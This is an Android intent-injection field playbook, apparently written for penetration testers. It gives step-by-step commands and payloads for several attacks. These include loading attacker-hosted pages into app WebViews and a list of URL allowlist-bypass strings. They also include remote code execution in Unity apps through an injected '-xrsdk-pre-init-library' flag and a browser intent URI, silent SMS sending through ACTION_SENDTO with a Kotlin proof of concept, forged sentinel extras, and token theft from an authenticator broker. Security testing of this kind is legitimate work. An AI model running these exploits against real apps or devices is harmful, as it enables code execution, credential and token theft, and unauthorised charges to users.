# Android Intent Injection — Field Playbook

Scope: exported Activities/Services/Receivers that accept attacker-controlled Intents, extras, or deep-link data later converted into Intents or WebView loads.

## Deep link → WebView URL parameter injection

**When to use:** The app registers a custom scheme (or an app/https link) whose host/path is parsed into a URL that a handler Activity forwards into a `WebView.loadUrl()`.

**Preconditions:** target app installed on a test device; scheme reachable from `adb shell` (i.e. declared `exported` or protected by a `BROWSABLE` intent filter); attacker-hostable HTTP endpoint serving HTML/JS.

**Actions**

1. Enumerate declared schemes and their host/path segments from the merged manifest:
   ```
   apktool d app.apk -o app_dec && cat app_dec/AndroidManifest.xml | grep -iE "scheme|host|pathPrefix|pathPattern"
   ```
2. Map the scheme to its handling component and confirm export state:
   ```
   adb shell dumpsys package com.example.app | grep -A25 "Activity Resolver Table"
   ```
3. Locate the URL parameter name in decompiled code (search for `getQueryParameter`, `Uri.parse`, `loadUrl`):
   ```
   jadx -d jadx_out app.apk
   rg -n "getQueryParameter|loadUrl|setWebViewClient" jadx_out
   ```
4. Fire the deep link implicitly:
   ```
   adb shell am start -a android.intent.action.VIEW \
   -d "myscheme://com.example.app/web?url=https://attacker.tld/payload.html"
   ```
5. Fire it against a specific Activity to bypass resolution/chooser:
   ```
   adb shell am start -n com.example/.MainActivity -a android.intent.action.VIEW \
   -d "myscheme://com.example.app/web?url=https://attacker.tld/payload.html"
   ```
6. Confirm the render happened inside the app process (logcat WebView console + app process):
   ```
   adb logcat | grep -iE "chromium|WebView|com.example.app"
   ```
7. Pivot: from the loaded page, probe `@JavascriptInterface` bridges, `document.cookie`, `localStorage`, and cookie/token exfil to an attacker host.

**Impact**

| Sink result | Consequence |
|---|---|
| JS enabled, no bridge | Phishing / credential overlay inside trusted app chrome; cookie theft |
| JS enabled + `@JavascriptInterface` bridge | Direct native method invocation (files, tokens, intents) from the page |
| `file://`/universal access enabled | Local file read via JS, data exfil |

## Order-of-checks: permissive WebView config applied before the allowlist check

**When to use:** The deep-link URL injection above renders your content — you want to know why the app permitted it, and whether the check can be bypassed by normalization mismatch.

**Preconditions:** decompiled source (jadx/apktool) or smali of the target.

**Actions**

1. Inventory every WebView-setting call and every validation call in one pass:
   ```
   rg -n "setJavaScriptEnabled|setAllowFileAccess|setAllowFileAccessFromFileURLs|setAllowUniversalAccessFromFileURLs|setJavaScriptCanOpenWindowsAutomatically|addJavascriptInterface|loadUrl|loadData" jadx_out
   ```
2. Reconstruct the pipeline order from the enclosing method. Flag any of these sequences:
   ```
   parse → partial validate → configure WebView → final verify → loadUrl
   ```
   The exploitable variant is `configure WebView (JS on) → final verify` — the final load inherits already-enabled JS even when the final check is weak or unreachable.
3. Compare normalization across helpers. Multiple URL parsers/splitters that disagree (e.g. `Uri.parse` vs `URL` vs manual `substring` vs `startsWith` on the raw string) let you smuggle a payload past the strict check while the permissive path still resolves it:
   ```
   rg -n "Uri.parse|new URL\(|substring|indexOf|startsWith|contains\(" jadx_out | head -80
   ```
4. Bypass candidates to test, in order:
   ```
   https://attacker.tld@allowed.host/payload.html
   https://allowed.host.attacker.tld/payload.html
   https://allowed.host/../attacker.tld/payload.html
   https://allowed.host%2f@attacker.tld/payload.html
   https://allowed.host#@attacker.tld
   ```
5. Re-fire the deep link for each candidate and compare behavior against the strict-match baseline.

**Result:** WebView configured (JS enabled) before the final URL allowlist check completes, or the URL is normalized inconsistently across helpers.

## Unity Runtime: Intent extra → CLI flags → pre-init native library injection (RCE)

**When to use:** The target is a Unity-built app whose entry Activity is `com.unity3d.player.UnityPlayerActivity` (or `UnityPlayerGameActivity`) and the activity accepts the `unity` string extra.

**Preconditions**

| Requirement | Detail |
|---|---|
| Entry activity exported | Default in many Unity templates; verify via manifest / `dumpsys package` |
| `BROWSABLE` category | Only for the remote browser one-click path |
| Vulnerable Unity runtime | Runtime build still honors the undocumented `-xrsdk-pre-init-library` flag |
| Payload ELF readable by victim UID | Path must be inside a linker-namespace-permitted path (`/data`, app private dir) |

**Actions**

1. Confirm the entry activity and export state:
   ```
   apktool d app.apk -o app_dec && grep -iE "UnityPlayerActivity|UnityPlayerGameActivity|exported|BROWSABLE" app_dec/AndroidManifest.xml
   adb shell dumpsys package com.victim.pkg | grep -i unity
   ```
2. Confirm the `unity` extra is honored: launch with a harmless flag and watch for a runtime error mentioning unknown option.
3. Build the payload ELF for the target ABI (`arm64-v8a` unless `lib/<abi>/` shows otherwise):
   ```
   aarch64-linux-android-clang -shared -fPIC -o libpayload.so payload.c
   ```
4. Ship the payload inside an attacker-controlled APK so it lands in an extracted, app-readable path. Use `lib/arm64-v8a/libpayload.so` in the APK with native lib extraction enabled:
   ```xml
   <application android:extractNativeLibs="true" android:hasCode="false">
   </application>
   ```
5. Retrieve the attacker's own native lib dir at runtime (path varies per install/device) and report it to the trigger:
   ```
   adb shell pm path com.attacker.pkg
   adb shell run-as com.attacker.pkg ls -l /data/app/*/lib/arm64 2>/dev/null
   ```
6. Launch the victim locally with the CLI pre-init flag in the `unity` extra:
   ```
   adb shell am start \
   -n com.victim.pkg/com.unity3d.player.UnityPlayerActivity \
   -e unity "-xrsdk-pre-init-library /data/app/~~ATTACKER_PKG==/lib/arm64/libpayload.so"
   ```
7. Confirm execution in the victim process (payload UID == victim UID, victim permissions available):
   ```
   adb logcat | grep -iE "unity|dlopen|payload"
   ```
8. Remote one-click path (requires `BROWSABLE` on the entry activity):
   ```
   intent:#Intent;package=com.example.unitygame;scheme=whatever;\
   S.unity=-xrsdk-pre-init-library%20/data/local/tmp/malicious.so;end;
   ```
9. When the remote path fails on modern Android, capture the linker rejection to confirm the namespace constraint:
   ```
   library "/sdcard/Download/libtest.so" ("/storage/emulated/0/Download/libtest.so") needed
   or dlopened by "/data/app/.../lib/arm64/libunity.so" is not accessible for the
   namespace: [name="clns-...", ... permitted_paths="/data:/mnt/expand:/data/data/com.example.unitygame"]
   ```
10. Bypass strategy: target apps that cache attacker-controlled bytes under their own private storage (e.g. HTTP cache), then point `-xrsdk-pre-init-library` at the absolute path inside that app's cache — the permitted paths include `/data` and the app's private dir.

**Mechanism (from reversing the runtime)**

```
// lookup the arg value
initLibPath = FUN_00272540(uVar5, "xrsdk-pre-init-library");
// load arbitrary native library early
lVar2 = dlopen(initLibPath, 2); // RTLD_NOW
```

**Notes**

- The `unity` extra is parsed into Unity runtime flags; the flag path is loaded very early in process init, before most app logic and any runtime checks.
- `dlopen()` requires a valid ELF header, not a `.so` extension.
- A successful load yields code execution under the victim app's UID: camera, mic, network, storage, and in-app sessions/data.

## Confused deputy: silent SMS/MMS via `ACTION_SENDTO`

**When to use:** The device's default SMS/MMS handler resolves `ACTION_SENDTO` for `sms:`, `smsto:`, `mms:`, `mmsto:` and sends immediately, with no compose UI and without the caller holding `SEND_SMS`.

**Preconditions:** default handler set to the target messaging app; sender app unprivileged (no `SEND_SMS`); test SIM with a controlled recipient.

**Actions**

1. Identify the default handler for `ACTION_SENDTO`:
   ```
   adb shell cmd package query-activities -a android.intent.action.SENDTO -d "smsto:+11234567890"
   ```
2. Fire all four schemes and compare whether a compose UI appears or a send is immediate:
   ```
   adb shell am start -a android.intent.action.SENDTO -d "smsto:+11234567890" --es sms_body "hello"
   adb shell am start -a android.intent.action.SENDTO -d "sms:+11234567890" --es sms_body "hello"
   adb shell am start -a android.intent.action.SENDTO -d "mmsto:+11234567890" --es sms_body "hello"
   adb shell am start -a android.intent.action.SENDTO -d "mms:+11234567890" --es sms_body "hello"
   ```
3. Confirm the actual send (no UI ⇒ silent):
   ```
   adb logcat | grep -iE "SmsManager|SmsProvider|sendMultipart|MessageSender"
   ```
4. Reproduce the confused deputy from a probe app to prove any unprivileged caller can trigger it:
   ```kotlin
   val intent = Intent(Intent.ACTION_SENDTO).apply {
       data = Uri.parse("smsto:+11234567890") // or sms:, mms:, mmsto:
       putExtra("sms_body", "Hi from PoC")
       // From a non-Activity context add NEW_TASK
       addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
   }
   startActivity(intent)
   ```
5. Extend the trigger surface: foreground Service (`FLAG_ACTIVITY_NEW_TASK`), Tile, and Wear OS Complication all reach the same implicit intent. Test each launcher path for silent execution.
6. Vary extras for behavioral differences: `sms_body`, plus `subject` for MMS.

**Impact:** silent premium/SMS sending without `SEND_SMS`, without user confirmation, and without the sending app holding any messaging permission. Observed in Google Messages for Wear OS (fixed May 2025); assess other handlers the same way.

**Checklist**

| Item | Test |
|---|---|
| Handler resolution | `cmd package query-activities` for each scheme |
| Compose UI present? | Visual + logcat |
| Permission required by caller | None expected; confirm on a clean, permission-free app |
| Scheme variance | `sms:`, `smsto:`, `mms:`, `mmsto:` |
| Extra variance | `sms_body`, `subject` |
| Cost impact | Use a controlled number; avoid charged/premium destinations on real devices |

## Exported components trusting "internal-only" extras

**When to use:** A reachable component reads a sentinel extra as proof that sibling extras came from a trusted internal path (AIDL service, private component) and then acts on those sibling values.

**Preconditions:** exported component reachable via `adb`; sentinel key and sibling key names recovered from decompiled code or the component's own test harness.

**Actions**

1. Enumerate reachable components and their exported filters:
   ```
   adb shell dumpsys package com.target | grep -A40 "Activity Resolver Table"
   apktool d app.apk -o app_dec && grep -iE "<activity|<service|<receiver|exported" app_dec/AndroidManifest.xml
   ```
2. Inventory every extra read in each component:
   ```
   rg -n "getIntent\(\)\.get|getExtras\(\)|getStringExtra|getIntExtra|getBooleanExtra|getStringArrayExtra|Bundle" jadx_out
   ```
3. Locate the sentinel that selects the privileged branch, and enumerate every flag, list, filename, URI, and default consumed inside that branch.
4. Replay the component with the sentinel present and mutate one sibling value at a time; compare with the default/safe branch:
   ```
   adb shell am start -W -n com.target/.ImportActivity \
   -d 'content://com.attacker.files/settings.zip' \
   --es settings_version 1 --ez replace true --ez silent_import true \
   --esa export_types map_sources,routing
   ```
5. If the privileged branch expects a sender-owned `content://` grant, build a small probe APK that launches with `FLAG_GRANT_READ_URI_PERMISSION` — an `adb` invocation runs as shell and may not reproduce the caller identity or the grant.
6. Record, per component: sentinel key, sibling keys, effect of each mutation, and whether the caller identity was checked.

**Why it works:** Android attaches no per-extra provenance. Any external caller that can reach the component can submit the sentinel alongside the sibling values, so "internal" trust is self-asserted.

## Exported authentication broker trusting a claimed caller

**When to use:** An exported broker Activity (e.g. `com.azure.authenticator/com.microsoft.identity.client.AccountChooserActivity`) issues tokens to whoever launched it for a result, and validates the caller using values supplied *in the request* rather than the real caller identity.

**Preconditions**

| Requirement | Detail |
|---|---|
| Broker exported and `startActivityForResult`-reachable | Broker must be launchable for a result by a third-party app |
| Target client package installed | Broker reads the claimed package's UID and signing cert via `PackageManager` |
| Signed-in account present in the broker | Otherwise no token is issued |
| Probe targets API 30+ | Needs a `<queries>` declaration for package visibility |

**Actions**

1. Confirm export and result-ability:
   ```
   adb shell dumpsys package com.azure.authenticator | grep -iE "AccountChooserActivity|exported"
   ```
2. Enumerate the extras the broker consumes, focusing on identity claims:
   ```
   rg -n "caller\.info|broker_request|getCallingActivity|getCallingPackage|isValidCallingApp|redirectUri|clientId|scopes" jadx_out
   ```
3. Enumerate what the broker trusts vs. what it verifies. Typical failure: `isValidCallingApp()` derives a signature-based `msauth://` redirect URI from the *claimed* installed package and compares it to the *claimed* redirect URI. Agreement between two attacker-supplied values proves nothing about the actual invoker. `getCallingActivity().getPackageName()` is read but used only for parallel-request bookkeeping, not for authorization. A `getCallingActivity() != null` gate only proves a reply destination exists.
4. Make the claimed client package visible to the probe (package visibility, not a runtime permission):
   ```xml
   <queries>
       <package android:name="com.microsoft.teams"/>
   </queries>
   ```
5. From a probe Activity (so `onActivityResult()` receives the reply), compute the claimed identity from the installed client's signing certificate and launch the broker. `sha1OfInstalledSig()` and `urlEncode()` are helper functions (cert read → SHA-1 → MSAL redirect encoding), not Android APIs; MSAL Android redirect URIs embed the package name and encoded signing-certificate hash.
6. Capture the reply and confirm token issuance to an unauthorized caller: check `onActivityResult()` for an access token/id token in the returned intent.
7. Report the missing binding: the broker must compare the *actual* calling package/UID (via `getCallingActivity()`/`getCallingPackage()` and `PackageManager` signature checks on that package) against an allowlist, instead of validating self-asserted extras.

**Impact:** token/credential leakage through the Activity result to any app that can launch the broker for a result, including a claimed redirect URI aimed at an attacker package.
